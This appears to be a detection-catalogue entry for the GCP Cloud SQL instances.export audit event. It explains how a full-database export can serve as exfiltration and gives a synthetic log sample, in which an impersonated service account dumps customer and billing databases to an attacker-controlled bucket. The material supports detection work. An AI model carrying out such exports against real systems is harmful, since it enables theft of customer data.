---
title: cloudsql.instances.export
description: Exports data from a Cloud SQL instance to a Cloud Storage bucket.
tactics:
  - exfiltration
  - collection
techniques:
  - T1537
  - T1213.006
csp: GCP
service: GCP - Cloud SQL
tags: ["GCP", "Cloud SQL"]
---

### Event

Exports data from a Cloud SQL instance to a Cloud Storage bucket.

### Security Context

- Exporting a Cloud SQL instance writes the full database (or selected databases) as a SQL dump or CSV to a Cloud Storage bucket — a single operation that copies customer records, credentials, and application state out of the database engine.
- Directing the export to an external or attacker-controlled bucket moves the data outside the database's network boundary in one call, bypassing table- and row-level access controls that would constrain a normal query path.

### Log Source

Cloud Audit Logs

### Sample Event

Adversarial. Draco — already operating with `occamy-pipeline@` impersonation — exports the entire `niffler-archive` Cloud SQL MySQL instance (production customer DB) as a SQL dump into the adversary-controlled `gs://draco-exfil-bucket-666/cloudsql-dump/` URI. This is a single-API-call full-database exfil that bypasses table-level network controls.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "status": {},
    "authenticationInfo": {
      "principalEmail": "occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "principalSubject": "serviceAccount:occamy-pipeline@fantasticlogs-prod.iam.gserviceaccount.com",
      "serviceAccountDelegationInfo": [
        {
          "firstPartyPrincipal": {
            "principalEmail": "draco@fantasticlogs.cloud"
          }
        }
      ]
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "google-cloud-sdk gcloud/465.0.0 command/gcloud.sql.export.sql invocation-id/90000000000000000000001111101001 environment/None environment-version/None client-os/LINUX client-os-ver/(5,15,0) client-pltf-arch/x86_64 interactive/False from-script/False python/3.11.6 term/xterm-256color (Linux 5.15.0-1052-aws),gzip(gfe)",
      "requestAttributes": {
        "time": "2026-04-15T17:09:42.221987654Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "cloudsql.googleapis.com",
    "methodName": "cloudsql.instances.export",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod/instances/niffler-archive-mysql",
        "permission": "cloudsql.instances.export",
        "granted": true,
        "resourceAttributes": {
          "service": "cloudsql.googleapis.com",
          "name": "projects/fantasticlogs-prod/instances/niffler-archive-mysql",
          "type": "sqladmin.googleapis.com/Instance"
        }
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/instances/niffler-archive-mysql",
    "request": {
      "@type": "type.googleapis.com/google.cloud.sql.v1beta4.SqlInstancesExportRequest",
      "project": "fantasticlogs-prod",
      "instance": "niffler-archive-mysql",
      "body": {
        "exportContext": {
          "kind": "sql#exportContext",
          "fileType": "SQL",
          "uri": "gs://draco-exfil-bucket-666/cloudsql-dump/niffler-archive-2026-04-15.sql.gz",
          "databases": [
            "customers",
            "billing"
          ],
          "offload": false
        }
      }
    },
    "response": {
      "@type": "type.googleapis.com/google.cloud.sql.v1beta4.Operation",
      "kind": "sql#operation",
      "name": "operation-1776278982-export-001111101001",
      "operationType": "EXPORT",
      "status": "PENDING",
      "user": "draco@fantasticlogs.cloud",
      "insertTime": "2026-04-15T17:09:42.300000000Z",
      "startTime": "2026-04-15T17:09:42.318000000Z",
      "targetId": "niffler-archive-mysql",
      "targetProject": "fantasticlogs-prod",
      "targetLink": "https://sqladmin.googleapis.com/sql/v1/projects/fantasticlogs-prod/instances/niffler-archive-mysql",
      "selfLink": "https://sqladmin.googleapis.com/sql/v1/projects/fantasticlogs-prod/operations/operation-1776278982-export-001111101001"
    }
  },
  "insertId": "evt001111101001",
  "resource": {
    "type": "cloudsql_database",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "database_id": "fantasticlogs-prod:niffler-archive-mysql",
      "region": "us-central1"
    }
  },
  "timestamp": "2026-04-15T17:09:42.187654321Z",
  "severity": "INFO",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Fdata_access",
  "operation": {
    "id": "operation-1776278982-export-001111101001",
    "producer": "cloudsql.googleapis.com",
    "first": true
  },
  "receiveTimestamp": "2026-04-15T17:09:42.567890123Z"
}
```
